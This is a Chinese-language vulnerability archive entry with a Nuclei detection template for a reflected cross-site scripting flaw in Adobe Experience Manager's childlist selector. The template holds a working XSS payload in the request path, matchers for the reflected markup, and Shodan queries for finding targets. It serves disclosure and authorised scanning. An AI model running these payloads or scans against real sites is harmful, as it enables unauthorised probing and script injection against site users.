---
title: 'aem-xss-childlist: Adobe Experience Manager Childlist Selector - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: adobe
product: Adobe Experience Manager Childlist Selector
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-childrenlist-xss.yaml
biupoc_url: https://poc.biu.life/ti/f8Zk2p80EMK_PCtJl9tpQvaE4i4tJ8Hbjevd_bQXPx9v7xg5ZWlDHgMEWw5idmZEUlDv-NQZAaD42ofVWXS0wP3CTd1a_qENFYClBiOUKoOxCELxiMPD5tPHbQYDHaKX0Q7f
references:
- https://github.com/Cappricio-Securities/aem-xss
- https://hackerone.com/reports/1842801
- https://hackerone.com/reports/1842800
- https://experienceleaguecommunities.adobe.com/adobe-experience-manager-sites-8/how-to-prevent-xdd-attack-to-childlist-selector-in-aem-29170
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-xss-childlist-selector.yaml
---

# aem-xss-childlist: Adobe Experience Manager Childlist Selector - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/f8Zk2p80EMK_PCtJl9tpQvaE4i4tJ8Hbjevd_bQXPx9v7xg5ZWlDHgMEWw5idmZEUlDv-NQZAaD42ofVWXS0wP3CTd1a_qENFYClBiOUKoOxCELxiMPD5tPHbQYDHaKX0Q7f) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Adobe Experience Manager Childlist Selector
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Adobe Experience Manager contains a cross-site scripting vulnerability via requests using the childlist selector when a dispatcher does not respect the content type responded by AEM and flips from application/json to text/html. As a consequence, the reflected suffix is executed and interpreted in the browser.

## PoC

```yaml
id: aem-xss-childlist

info:
  name: Adobe Experience Manager Childlist Selector - Cross-Site Scripting
  author: theabhinavgaur
  severity: medium
  description: |
    Adobe Experience Manager contains a cross-site scripting vulnerability via requests using the childlist selector when a dispatcher does not respect the content type responded by AEM and flips from application/json to text/html. As a consequence, the reflected suffix is executed and interpreted in the browser.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
    cpe: cpe:2.3:a:adobe:experience_manager:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    shodan-query:
      - http.title:"AEM Sign In"
      - http.component:"Adobe Experience Manager"
    product: experience_manager
    vendor: adobe
  tags: xss,aem,adobe,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/{{rand_base(4)}}<img src=x data'a'onerror=alert(domain)>.childrenlist.html"
      - "{{BaseURL}}/{{rand_base(4)}}<br><br>please%20authenticate<br><br>.childrenlist.html"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<img src="x" data onerror="alert(domain)"/>'
          - '<br /><br />please authenticate<br /><br />'
        condition: or

      - type: word
        part: body
        words:
          - 'data-coral-columnview-id'

      - type: word
        part: content_type
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e80cd928fb39bf8708049a09059c9253ac550902016631edfc61cd93b72171e5022100fbd07441498dc9ed41165c0cf01ff0c26f45c5526aaf198b213012799ad3ed2e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-xss-childlist-adobe-experience-manager-childlist-selector-cross-site-scripting.yaml`](../../pocs/2025/2025_aem-xss-childlist-adobe-experience-manager-childlist-selector-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-childrenlist-xss.yaml
- https://github.com/Cappricio-Securities/aem-xss
- https://hackerone.com/reports/1842801
- https://hackerone.com/reports/1842800
- https://experienceleaguecommunities.adobe.com/adobe-experience-manager-sites-8/how-to-prevent-xdd-attack-to-childlist-selector-in-aem-29170
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-xss-childlist-selector.yaml
